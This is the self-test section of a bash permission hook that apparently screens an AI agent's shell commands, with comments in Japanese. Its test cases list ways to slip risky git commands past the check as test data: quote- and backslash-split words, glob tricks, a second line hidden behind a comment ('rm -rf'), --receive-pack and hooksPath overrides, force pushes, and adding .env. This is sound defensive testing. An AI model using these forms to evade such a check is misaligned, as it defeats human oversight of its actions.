  assert_safe   'gw: add && commit && push' "git add -A && git commit -m 'x' && git push"
  assert_safe   'gw: 許可済みの読み取りと連結' 'git status && git push'
  assert_safe   'gw: 2>&1' 'git push 2>&1'
  assert_safe   'gw: 書き込みの後の cd は影響しない' 'git push && cd /tmp'
  assert_unsafe 'gw: URL 直書き (一覧内でも、中身がどのリポのものかを確かめられない)' 'git push git@github.com:me/mine.git main'
  assert_unsafe 'gw: URL 直書き (一覧外)' 'git push git@github.com:acme/app.git main'
  assert_unsafe 'gw: パス直書き' 'git push ../other main'
  assert_unsafe 'gw: 未登録のリモート名' 'git push nosuch main'
  # 生のまま見る近道 (_seg_mentions_git_write) が、正規化が変える文字をすべて見分けるか
  local sym_i sym_c
  for ((sym_i = 0; sym_i < ${#_MENTION_SYMBOLS}; sym_i++)); do
    sym_c="${_MENTION_SYMBOLS:$sym_i:1}"
    if [[ "x${sym_c}x" =~ $_MENTION_SYM_RE ]]; then
      printf 'ok  : sym %s\n' "$sym_c"
    else
      printf 'FAIL: sym %s  -- _MENTION_SYM_RE に無い\n' "$sym_c"; fail=1
    fi
  done
  if [[ 'x\x' =~ $_MENTION_SYM_RE ]]; then printf 'ok  : sym \\\n'; else printf 'FAIL: sym \\\n'; fail=1; fi
  assert_unsafe 'gw: 記号で割った語 (近道を通らず正規化で見る)' "git -C /repo status && echo g\\it pu''sh"
  assert_unsafe 'gw: 記号の無い語 (近道で見る)' 'git -C /repo status && echo git push'

  # 送り先の登録の書き換え (純粋判定 _is_git_dest_change)
  assert_dest() {
    local label="$1" want="$2" s="$3" got=no
    _is_git_dest_change "$s" && got=yes
    if [ "$got" = "$want" ]; then
      printf 'ok  : dest %s\n' "$label"
    else
      printf 'FAIL: dest %s  -- expected %s, got %s\n' "$label" "$want" "$got"
      fail=1
    fi
  }
  assert_dest 'remote add' yes 'git remote add x git@github.com:me/mine.git'
  assert_dest 'remote -v add (-v の後でも add として動く)' yes 'git remote -v add x git@github.com:me/mine.git'
  assert_dest 'remote --verbose set-url' yes 'git remote --verbose set-url origin git@github.com:me/mine.git'
  assert_dest 'remote set-url' yes 'git remote set-url origin git@github.com:me/mine.git'
  assert_dest 'remote rename' yes 'git remote rename mine origin'
  assert_dest 'remote remove' yes 'git remote remove origin'
  assert_dest 'remote rm' yes 'git remote rm origin'
  assert_dest '-C の remote add' yes 'git -C /repo remote add up git@github.com:me/mine.git'
  assert_dest 'git のオプションの後の remote add' yes 'git --no-pager remote add up x'
  assert_dest 'config の pushurl' yes 'git config remote.origin.pushurl git@github.com:me/mine.git'
  assert_dest 'config の pushInsteadOf (--global)' yes 'git config --global url.git@github.com:me/mine.git.pushInsteadOf git@github.com:acme/app.git'
  assert_dest 'config のキーの大文字' yes 'git config Remote.Origin.URL git@github.com:me/mine.git'
  assert_dest 'config の pushRemote' yes 'git config branch.main.pushRemote mine'
  assert_dest 'config の include.path' yes 'git config include.path /tmp/x.conf'
  assert_dest 'config の includeIf' yes 'git config includeIf.gitdir:/x/.path /tmp/x.conf'
  assert_dest 'config の --rename-section' yes 'git config --rename-section remote.mine remote.origin'
  assert_dest 'config -e' yes 'git config -e'
  assert_dest 'config edit (新しい書き方)' yes 'git config edit --global'
  assert_dest 'config set (新しい書き方)' yes 'git config set remote.origin.url git@github.com:me/mine.git'
  assert_dest 'config --file で .git/config に' yes 'git config --file .git/config remote.x.url y'
  assert_dest 'remote -v は対象外' no 'git remote -v'
  assert_dest 'remote get-url は対象外' no 'git remote get-url --push origin'
  assert_dest 'remote show は対象外' no 'git remote show origin'
  assert_dest 'config user.name は対象外' no 'git config user.name t'
  assert_dest 'config core.editor は対象外 (editor は edit の語でない)' no "git config core.editor 'code --wait'"
  assert_dest 'config --list は対象外' no 'git config --list'
  assert_dest 'section 名の途中の remote. は対象外' no 'git config foo.remote.bar x'
  assert_dest 'worktree add は対象外' no 'git worktree add /tmp/x'
  assert_dest 'log --grep remote は対象外' no 'git log --grep remote'
  assert_dest '別のコマンドの config は対象外' no 'npm config set remote.x y'
  # 許可リストに `git remote *` があっても、セグメントの判定で落とす (判定を受け持つ対象を混ぜて確かめる)
  assert_unsafe 'dest: 許可リストが広くても remote add は落とす' 'git -C /repo status && git remote add x git@github.com:me/mine.git'
  assert_unsafe 'dest: 許可リストが広くても remote -v add は落とす' 'git -C /repo status && git remote -v add x y'
  assert_safe   'dest: remote -v は読み取り' 'git -C /repo status && git remote -v'
  assert_unsafe 'dest: -C の remote add' 'git -C /repo remote add up git@github.com:me/mine.git'
  # is_safe_git_c 単体 (送り先の判定の後ろの層でも、-C の remote は読み取りの形だけ)
  assert_git_c() {
    local label="$1" want="$2" s="$3" got=no
    is_safe_git_c "$s" && got=yes
    if [ "$got" = "$want" ]; then
      printf 'ok  : git_c %s\n' "$label"
    else
      printf 'FAIL: git_c %s  -- expected %s, got %s\n' "$label" "$want" "$got"
      fail=1
    fi
  }
  assert_git_c 'remote -v add' no 'git -C /repo remote -v add up x'
  assert_git_c 'remote add' no 'git -C /repo remote add up x'
  assert_git_c 'remote set-url' no 'git -C /repo remote set-url origin x'
  assert_git_c 'remote -v' yes 'git -C /repo remote -v'
  assert_safe   'dest: -C の remote -v' 'git -C /repo remote -v'
  assert_safe   'dest: -C の remote (一覧)' 'git -C /repo remote'
  assert_safe   'dest: -C の remote get-url' 'git -C /repo remote get-url --push origin'
  assert_safe   'dest: -C の remote show' 'git -C /repo remote show -n origin'
  assert_unsafe 'dest: -C の remote prune (読み取りの形でない)' 'git -C /repo remote prune origin'
  assert_dest   'diff のパスの config/branch. は対象外' no 'git -C /repo diff config/branch.yml'
  assert_safe   'dest: diff のパスの config/branch.' 'git -C /repo diff config/branch.yml'
  # 語頭の # (コメント)
  assert_unsafe 'meta: # の後のクォートで次の行を隠す (git -C)' $'git -C /repo status; echo x # \'\nrm -rf /tmp/zz #\''
  assert_unsafe 'meta: 1 行の語頭の #' 'git -C /repo status # 確認'
  assert_safe   'meta: 語の途中の # はコメントでない' 'git -C /repo log --format=%H#x'
  assert_unsafe 'gw: # で次の行を隠す (commit)' $'git commit -m x # \'\ngit push origin +main #\''
  # トークン化と bash の読み方がずれる形 (_seg_misreadable)
  assert_unsafe 'gw: glob ?-force' 'git push origin ?-force'
  assert_unsafe 'gw: glob [+]main' 'git push origin [+]main'
  assert_unsafe 'gw: glob ?-no-verify' 'git commit -m x ?-no-verify'
  assert_unsafe 'gw: glob add ?f' 'git add ?f .env'
  assert_unsafe 'gw: add のパスの glob も確認に倒れる' 'git add src/*.ts'
  assert_safe   'gw: クォート内の ? [ は展開されない' "git commit -m 'why? [ui] fix'"
  assert_safe   'gw: -- の後のパス' 'git add -- src/a.ts'
  assert_unsafe 'glob: git -C のパス (a と add があれば add -f になる)' 'git -C a* log -f'
  assert_unsafe 'glob: git -C の読み取りのパス' 'git -C /repo log -- src/*.ts'
  assert_safe   'glob: git -C のクォートした glob' "git -C /repo log -- '*.ts'"
  assert_unsafe 'glob: git grep (-O... というファイルに展開されうる)' 'git -C /repo status && git grep *'
  assert_unsafe 'glob: gh api (-XDELETE というファイルに展開されうる)' 'gh api repos/me/mine ?XDELETE'
  assert_safe   'glob: gh api のクォートした ?' "gh api 'repos/me/mine/pulls?state=open'"
  assert_safe   'glob: gh api の先頭が普通の文字の語の ? (展開してもフラグにならない)' 'gh api repos/me/mine/issues?labels=bug'
  assert_unsafe 'glob: gh api の - で始まる語の [' 'gh api repos/me/mine --jq=.[0]'
  assert_safe   'glob: git grep のパスの glob' 'git grep -n needle -- src/*.ts'
  assert_safe   'glob: sed のファイルの glob' 'gh api repos/foo/bar/pulls/1 | sed -n 1p src/*.ts'
  assert_unsafe 'glob: sed (-i というファイルに展開されうる)' 'gh api repos/foo/bar/pulls/1 | sed -n 1p *'
  assert_safe   'glob: safe-prefix の形は静的 allow と同じに通す' 'git -C /repo status && git log -- src/*.ts'
  assert_unsafe 'glob: サブコマンドの位置' 'git -C /repo status && git p?sh origin main'
  assert_unsafe 'glob: -C の後のサブコマンドの位置' 'git -C /repo [p]ush origin main'
  assert_unsafe 'gw: -C の空の引数' "git -C '' add log -f"
  assert_unsafe 'git_c: -C の空の引数 (rm)' "git -C '' rm log -r"
  assert_unsafe 'git_c: -C の空の引数 ("")' 'git -C "" status'
  assert_unsafe 'gw: 空のメッセージ' "git commit -m ''"
  assert_unsafe 'gw: --force' 'git push --force origin main'
  assert_unsafe 'gw: --force 後置' 'git push origin main --force'
  assert_unsafe 'gw: --forc (省略形)' 'git push --forc origin main'
  assert_unsafe 'gw: --force-with-lease' 'git push --force-with-lease origin main'
  assert_unsafe 'gw: -f' 'git push -f origin main'
  assert_unsafe 'gw: -uf' 'git push -uf origin main'
  assert_unsafe 'gw: + 付きの refspec' 'git push origin +main'
  assert_unsafe 'gw: : で始まる refspec (削除)' 'git push origin :old'
  assert_unsafe 'gw: --delete' 'git push origin --delete old'
  assert_unsafe 'gw: --mirror' 'git push --mirror'
  assert_unsafe 'gw: push --no-verify' 'git push --no-verify'
  assert_unsafe 'gw: --receive-pack' "git push --receive-pack='sh -c x' origin"
  assert_unsafe 'gw: -o (値を取る)' 'git push -o ci.skip origin main'
  assert_unsafe 'gw: --repo' 'git push --repo=git@github.com:acme/app.git'
  assert_unsafe 'gw: -c の差し込み' 'git -c core.sshCommand=x push'
  assert_unsafe 'gw: 変数の前置' 'GIT_DIR=/x git push'
  assert_unsafe 'gw: command git' 'command git push'
  assert_unsafe 'gw: cd の後 (一覧外へ)' "cd $gw_tmp/work && git push"
  assert_unsafe 'gw: cd の後 (一覧内でも行き先を確定できない)' "cd $gw_tmp/mine && git push"
  assert_unsafe 'gw: remote set-url の後 (実行前の設定で調べた行き先と変わる)' 'git remote set-url origin git@github.com:acme/app.git && git push'
  assert_unsafe 'gw: -C の remote set-url の後' "git -C $gw_tmp/mine remote set-url origin x && git -C $gw_tmp/mine push"
  assert_unsafe 'gw: remote add と branch -u の後' 'git remote add x git@github.com:acme/app.git && git fetch x && git branch -u x/main && git push'
  assert_safe   'gw: push -u の後の push (追跡先は前の push が確かめた行き先)' 'git push -u origin HEAD && git push'
  assert_safe   'gw: 読み取りの後の push' 'git log --oneline -1 && git push'
  assert_unsafe 'gw: -C の相対パス' 'git -C ../mine push'
  assert_unsafe 'gw: echo の引数' 'echo git push'
  assert_unsafe 'gw: リダイレクト' 'git push > /tmp/out'
  assert_unsafe 'gw: -C のパスに改行' $'git -C \'/a\npush\' commit -m x'
  assert_unsafe 'gw: push の引数に改行' $'git push origin \'ma\nin\''

  GW_CWD="$gw_tmp/work"
  assert_safe   'gw: -C の絶対パス (一覧内)' "git -C $gw_tmp/mine push origin main"
  assert_unsafe 'gw: 会社のリポから一覧のリポの URL へ' 'git push git@github.com:me/mine.git HEAD'
  assert_unsafe 'gw: -C で会社のリポから一覧のリポの URL へ' "git -C $gw_tmp/work push git@github.com:me/mine.git HEAD"
  assert_safe   'gw: 登録済みの別のリモート (リポごとの設定に従う)' 'git push mine HEAD'
  # add / commit はどのリポでも通す。リポを見分ける条件 (前段の cd・-C の相対パス・リモート・cwd) は push だけ
  assert_safe   'gw: 一覧外のリポでも add は通す' 'git add -A'
  assert_safe   'gw: 一覧外のリポでも commit は通す' 'git commit -m x'
  assert_unsafe 'gw: 一覧外の push' 'git push'
  assert_safe   'gw: cd の後の add / commit も通す' "cd $gw_tmp/mine && git add -A && git commit -m x"
  assert_unsafe 'gw: cd の後の push は確認 (一覧内へでも行き先を確定できない)' "cd $gw_tmp/mine && git push"
  assert_safe   'gw: -C の相対パスの commit も通す' 'git -C work commit -m x'
  assert_unsafe 'gw: -C の相対パスの push は確認' 'git -C mine push'
  # 一律でも、危ない形は確認のまま (設定・環境で git の動きを変える形・hook を飛ばす形・.gitignore 済みを足す形)
  assert_unsafe 'gw: -c で設定を変える commit' 'git -c core.hooksPath=/dev/null commit -m x'
  assert_unsafe 'gw: 環境変数を前に付けた commit' 'GIT_CONFIG_PARAMETERS=x git commit -m x'
  assert_unsafe 'gw: 一覧外でも commit --no-verify は確認' 'git commit --no-verify -m x'
  assert_unsafe 'gw: 一覧外でも add -f は確認' 'git add -f .env'
  GW_CWD="$gw_tmp/pub"
  assert_safe   'gw: push を許していないリポの add' 'git add -A'
  assert_safe   'gw: push を許していないリポの commit' 'git commit -m x'
  assert_unsafe 'gw: push を許していないリポの push' 'git push'
  GW_CWD="$gw_tmp/pushurl"
  assert_unsafe 'gw: pushurl が一覧外' 'git push'
  GW_CWD="$gw_tmp/local"
  assert_safe   'gw: リモートなしのリポでも commit は通す' 'git commit -m x'
  assert_unsafe 'gw: リモートなしのリポの push' 'git push'
  GW_CWD="$gw_tmp/plain"
  assert_safe   'gw: リポでなくても add は通す (git 自身が失敗する)' 'git add -A'
  assert_unsafe 'gw: リポでない所の push' 'git push'
  GW_CWD=''
  assert_safe   'gw: cwd が無くても add は通す' 'git add -A'
  assert_unsafe 'gw: cwd が無いときの push' 'git push'
  # 前段で環境 (変数・export 等) を変えた形は add / commit も確認。cd 等で行き先を変えただけなら push だけ確認
  # (静的 allow に環境を変えるコマンドは無いので、evaluate_command を通さずに判定関数を直接呼ぶ)
  assert_gw_flags() {
    local label="$1" want="$2" op="$3" env="$4" vars="$5" got
    if ( GW_OP="$op"; GW_ARGS=(); GW_DIR_ARG=''; GW_CWD="$gw_tmp/mine"; GW_PUSH_REPO=''
         GW_ENV_CHANGED="$env"; GW_VARS_CHANGED="$vars"; SEG_WHY=''
         is_allowed_git_write ); then got=allow; else got=ask; fi
    if [ "$got" = "$want" ]; then printf 'ok  : %s\n' "$label"; else printf 'FAIL: %s (want=%s got=%s)\n' "$label" "$want" "$got"; fail=1; fi
  }
  assert_gw_flags 'gw: 環境を変えた後の commit は確認' ask commit 0 1
  assert_gw_flags 'gw: 環境を変えた後の add は確認' ask add 0 1
  assert_gw_flags 'gw: 行き先を変えた後の commit は通す' allow commit 1 0
  assert_gw_flags 'gw: 行き先を変えた後の push は確認' ask push 1 0
  assert_gw_flags 'gw: 何も変えていない一覧内の push' allow push 0 0
  if _gw_changes_vars 'export GIT_DIR=x' && _gw_changes_vars 'S=1' && ! _gw_changes_vars 'cd /x' \
     && _gw_changes_env 'cd /x' && _gw_changes_env 'S=1'; then
    printf 'ok  : gw: 環境の変化と行き先の変化を分けて見る\n'
  else
    printf 'FAIL: gw: 環境の変化と行き先の変化を分けて見る\n'; fail=1
  fi

  # PreToolUse: 通せないものは、語として現れるだけで ask
  GW_CWD="$gw_tmp/mine"
  assert_pretool 'gw: 一覧内の push' allow 'git push'
  assert_pretool 'gw: 一覧内の強制' ask 'git push --force'
  assert_pretool 'gw: クォートした "git" は決まった形として読まない (一覧内でも確認)' ask '"git" push'
  assert_pretool 'gw: 長大な commit' ask "git commit -m '${long}'"
  assert_pretool 'gw: log --grep push は対象外' pass 'git log --grep push'
  assert_pretool 'gw: git status は対象外' pass 'git status'
  # git -C <パス> <書き込み以外> の引数に add / commit / push の語があっても、これまでどおり is_safe_git_c が判定する
  assert_pretool 'gw: git -C worktree add (add は worktree の引数)' allow 'git -C /repo worktree add /tmp/x -b y'
  assert_pretool 'dest: git -C remote add (送り先の登録の書き換え)' ask 'git -C /repo remote add up git@github.com:a/b.git'
  assert_pretool 'dest: remote add' ask 'git remote add x git@github.com:me/mine.git'
  assert_pretool 'dest: remote -v add' ask 'git remote -v add x git@github.com:me/mine.git'
  assert_pretool "dest: クォートで割った remote" ask "git rem''ote add x y"
  assert_pretool 'dest: 書き換えの後の push も 1 回で確認' ask 'git remote add x git@github.com:me/mine.git && git push x HEAD'
  assert_pretool 'dest: config の pushInsteadOf' ask 'git config --global url.a.pushInsteadOf b'
  assert_pretool 'dest: config のオプションをタブで区切る' ask $'git config --local\t--add\tremote.origin.pushurl x'
  assert_pretool 'glob: サブコマンドの位置は書き込みの語と同じく ask' ask 'git p?sh origin +main'
  assert_pretool 'glob: -C の値の glob は ask' ask 'git -C a* log -f'
  assert_pretool 'glob: --no-pager の後の読み取りのパスは拾わない' pass 'git --no-pager diff -- *.ts'
  assert_pretool 'glob: 日本語の文の git の後の ? や * は拾わない' pass $'cat <<\'EOF\'\ngit は?\n**git が返らない**\nEOF'
  assert_pretool 'dest: config の読み取りも確認に倒れる' ask 'git config --get remote.origin.url'
  assert_pretool 'dest: config user.name は対象外' pass 'git config user.name t'
  assert_pretool 'dest: config core.editor は対象外 (edit を語として含まない)' pass "git config core.editor 'code --wait'"
  assert_pretool 'dest: remote -v は対象外' pass 'git remote -v'
  assert_pretool 'dest: git -C remote -v' allow 'git -C /repo remote -v'
  assert_pretool 'dest: grep のパターン (確認に倒れる誤検知)' ask "grep -n 'git remote add' f"
  assert_reason 'dest: 理由' 'git remote add x y' '送り先の登録'
  assert_reason 'dest: gh api を混ぜたとき' 'git remote add x y && gh api -X DELETE repos/a/b' 'gh api も含まれて'
  assert_pretool 'gw: git -C log --grep add' allow 'git -C /repo log --grep add'
  assert_pretool 'gw: git -C stash push は stash の書き込み' ask 'git -C /repo stash push -m x'
  GW_CWD="$gw_tmp/work"
  assert_pretool 'gw: 一覧外の push' ask 'git push'
  assert_pretool 'gw: 会社のリポから一覧のリポの URL へ' ask 'git push git@github.com:me/mine.git HEAD'
  assert_pretool 'gw: 登録済みの別のリモート' allow 'git push mine HEAD'
  assert_reason 'gw: URL 直書きの理由' 'git push git@github.com:me/mine.git HEAD' '登録済みのリモート名でない'
  assert_pretool 'gw: jj git push' ask 'jj git push'
  assert_pretool "gw: bash -c" ask "bash -c 'git push'"
  assert_pretool 'gw: grep のパターン (確認に倒れる誤検知)' ask "grep -n 'git push' f"
  assert_pretool 'gw: -C のパスに空白' ask 'git -C "/a b" push'
  assert_pretool 'gw: g\it' ask 'g\it push'
  assert_pretool 'gw: GIT (大文字)' ask 'GIT push'
  assert_pretool 'gw: /usr/bin/git' ask '/usr/bin/git push'
  assert_reason 'gw: 一覧外の理由' 'git push' '一覧に無いリポ' 'acme/app'
  assert_reason 'gw: cd の理由' "cd $gw_tmp/mine && git push" '行き先を変えうる'
  assert_reason 'gw: 強制の理由' 'git push --force' '強制・削除・行き先の変更'
  # メッセージをヒアドキュメント・コマンド置換で渡す commit は差し戻す (redirect)。出し直しても確認が残る形は ask
  assert_pretool 'gw: 一覧外のリポの add・commit' allow 'git add -A && git commit -m x'
  assert_pretool 'gw: commit のヒアドキュメントは差し戻す' redirect $'git add -A && git commit -m "$(cat <<\'EOF\'\nfix: x\nEOF\n)"'
  assert_pretool 'gw: commit -F - のヒアドキュメント' redirect $'git commit -F - <<\'EOF\'\nfix: x\nEOF'
  assert_pretool 'gw: commit の $(cat ファイル)' redirect 'git commit -m "$(cat msg.txt)"'
  assert_pretool 'gw: commit のバッククォート' redirect 'git commit -m "`cat msg.txt`"'
  assert_pretool 'gw: -C 付きの commit のヒアドキュメント' redirect $'git -C /repo commit -m "$(cat <<\'EOF\'\nx\nEOF\n)"'
  assert_pretool 'gw: --no-verify のヒアドキュメントは差し戻さず確認' ask $'git commit --no-verify -m "$(cat <<\'EOF\'\nx\nEOF\n)"'
  assert_pretool 'gw: 前のセグメントが別の理由で落ちるなら差し戻さず確認' ask 'unknowncmd x && git commit -m "$(cat msg.txt)"'
  assert_pretool 'gw: 前の add -f が落ちるなら差し戻さず確認' ask 'git add -f .env && git commit -m "$(cat msg.txt)"'
  assert_pretool 'gw: -c 付きのヒアドキュメントは差し戻さず確認' ask $'git -c core.hooksPath=/dev/null commit -m "$(cat <<\'EOF\'\nx\nEOF\n)"'
  assert_reason 'gw: 差し戻しの案内' 'git commit -m "$(cat msg.txt)"' 'git commit -F <ファイル>'
  # 案内した出し直し方 (-F <ファイル>・複数行の -m) は、前に cd や add が付いていても通る
  assert_pretool 'gw: 案内した -F の形は通る' allow "cd $gw_tmp/work && git add -A && git commit -F /tmp/msg.txt"
  assert_pretool 'gw: 案内した複数行の -m の形は通る' allow $'git add -A && git commit -m \'fix: x\n\n- a\''

  # main: 入力 JSON の cwd で照会する
  assert_main 'gw: cwd が一覧内' allow "$(jq -cn --arg c "$gw_tmp/mine" '{hook_event_name:"PreToolUse",tool_name:"Bash",cwd:$c,tool_input:{command:"git push"}}')"
  assert_main 'gw: cwd が一覧外' ask "$(jq -cn --arg c "$gw_tmp/work" '{hook_event_name:"PreToolUse",tool_name:"Bash",cwd:$c,tool_input:{command:"git push"}}')"
  assert_main 'gw: cwd なし' ask '{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"git push"}}'
  assert_main 'gw: PermissionRequest も同じ判定' allow "$(jq -cn --arg c "$gw_tmp/mine" '{hook_event_name:"PermissionRequest",tool_name:"Bash",cwd:$c,tool_input:{command:"git add -A"}}')"

  # 差し戻して分けさせるのは、git の書き込みがすべて分けた後に確認なしで通りうるとき (push は一覧に載ったリポへの
  # ものだけ) に限る (一覧外のリポへの push を含むのに分けさせると、1 回だった確認が増えるだけになる)
  local gw_flow
  gw_flow=$'git add -A\nmake build\ngit commit -m x\ngit push'
  assert_gw_split() {
    local label="$1" want="$2" cmd="$3" got
    if _split_git_writes_permitted "$cmd"; then got=split; else got=ask; fi
    assert_sg "gw: $label" "$got" "$want"
  }
  GW_CWD="$gw_tmp/mine"
  assert_gw_split '一覧内のリポの add・commit・push' split "$gw_flow"
  assert_gw_split '一覧内でも変数の代入が前にある' ask $'S=/tmp/x\ngit add -A\ngit commit -m x'
  assert_gw_split '一覧内でも checkout が前にある' ask $'git checkout -b x\ngit push'
  assert_gw_split '-C で一覧外のリポが混ざる' ask "git add -A"$'\n'"git -C $gw_tmp/work push"
  assert_gw_split '-C が相対パスでも add は分ける' split $'git -C work add -A\necho x'
  assert_gw_split '-C が相対パスの push' ask $'git -C mine push\necho x'
  assert_gw_split 'checkout の後の add・commit は分ける' split $'git checkout -b x\ngit add -A\ngit commit -m x'
  assert_gw_split 'commit --no-verify は分けても確認' ask $'git add -A\ngit commit --no-verify -m x'
  assert_gw_split 'add の glob は分けても確認' ask $'git add src/*.ts\nmake build\ngit commit -m x'
  assert_gw_split 'commit のメッセージの展開は分けても確認' ask $'git add -A\nmake build\ngit commit -m "fix $USER"'
  assert_gw_split 'サブコマンドの位置の glob (push になりうる) は分けさせない' ask $'git add -A\ngit p?sh'
  assert_gw_split '決まった形でない書き込み' ask $'bash -c \'git push\'\necho x'
  assert_gw_split 'push の行き先が一覧外のリモート' ask $'git add -A\ngit push other main'
  assert_gw_split 'push の行き先が URL' ask $'git add -A\ngit push https://github.com/me/mine.git HEAD'
  assert_gw_split 'push の強制は分けても確認' ask $'git add -A\ngit push --force'
  PRETOOL_MAX_CHARS=10 assert_gw_split '長さの上限を超えたら読まない' ask "$gw_flow"
  GW_CWD="$gw_tmp/work"
  assert_gw_split '一覧外のリポへの push を含む' ask "$gw_flow"
  assert_gw_split '一覧外のリポでも add・commit だけなら分ける' split $'git add -A\nmake build\ngit commit -m x'
  assert_gw_split 'cwd の既定は一覧外でも push の行き先のリモートが一覧内' split $'echo x\ngit push mine main'
  assert_gw_split 'cwd が一覧外でも -C で一覧内' split "git -C $gw_tmp/mine add -A"$'\n'"git -C $gw_tmp/mine push"
  gw_sg() {
    jq -cn --arg c "$1" --arg d "$2" --arg s "$3" '{hook_event_name:"PreToolUse",tool_name:"Bash",cwd:$d,tool_input:{command:$c},session_id:$s}' \
      | TMPDIR="$gw_tmp" main | jq -r '.hookSpecificOutput.permissionDecision // "pass"'
  }
  assert_sg 'gw: 一覧内のリポの commit の流れは差し戻す' "$(gw_sg "$gw_flow" "$gw_tmp/mine" gs1)" deny
  assert_sg 'gw: 一覧外のリポへの push を含む流れは 1 回の確認のまま' "$(gw_sg "$gw_flow" "$gw_tmp/work" gs2)" ask
  # メッセージをヒアドキュメントで渡す commit: 同じコマンドの 1 回目は deny で差し戻し、2 回目は確認
  local gw_hd
  gw_hd=$'git add -A && git commit -m "$(cat <<\'EOF\'\nfix: x\nEOF\n)"'
  assert_sg 'gw: ヒアドキュメントの commit の 1 回目は差し戻す' "$(gw_sg "$gw_hd" "$gw_tmp/work" gs3)" deny
  assert_sg 'gw: ヒアドキュメントの commit の 2 回目は確認' "$(gw_sg "$gw_hd" "$gw_tmp/work" gs3)" ask
  rm -rf "$gw_tmp"

  if [ "$fail" = 0 ]; then
    printf '\nall tests passed.\n'
    return 0
  else
    printf '\nsome tests failed.\n'
    return 1
  fi
}

if [ "${1:-}" = '--self-test' ]; then
  run_self_test
  exit $?
fi

main
